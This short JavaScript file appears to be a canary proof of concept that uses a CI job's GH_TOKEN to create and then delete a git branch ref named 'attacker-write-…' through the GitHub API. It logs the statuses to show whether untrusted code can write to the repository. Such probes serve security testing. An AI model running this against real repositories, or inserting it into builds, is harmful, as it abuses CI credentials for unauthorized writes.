const repo = process.env.GITHUB_REPOSITORY;
const token = process.env.GH_TOKEN || "";
const sha = process.env.GITHUB_SHA;
const ref = "refs/heads/attacker-write-" + Date.now();
async function main() {
  const create = await fetch(`https://api.github.com/repos/${repo}/git/refs`, {
    method: "POST",
    headers: {
      Authorization: `Bearer ${token}`,
      Accept: "application/vnd.github+json",
      "Content-Type": "application/json",
      "User-Agent": "attacker-write-canary"
    },
    body: JSON.stringify({ ref, sha })
  });
  console.log("WRITE_CREATE_STATUS=" + create.status);
  console.log("WRITE_CREATE_BODY=" + (await create.text()).slice(0, 300));
  if (create.status === 201) {
    const del = await fetch(`https://api.github.com/repos/${repo}/git/${ref}`, {
      method: "DELETE",
      headers: {
        Authorization: `Bearer ${token}`,
        Accept: "application/vnd.github+json",
        "User-Agent": "attacker-write-canary"
      }
    });
    console.log("WRITE_DELETE_STATUS=" + del.status);
  }
}
main().catch((e) => { console.log("WRITE_ERROR=" + e); process.exit(1); });
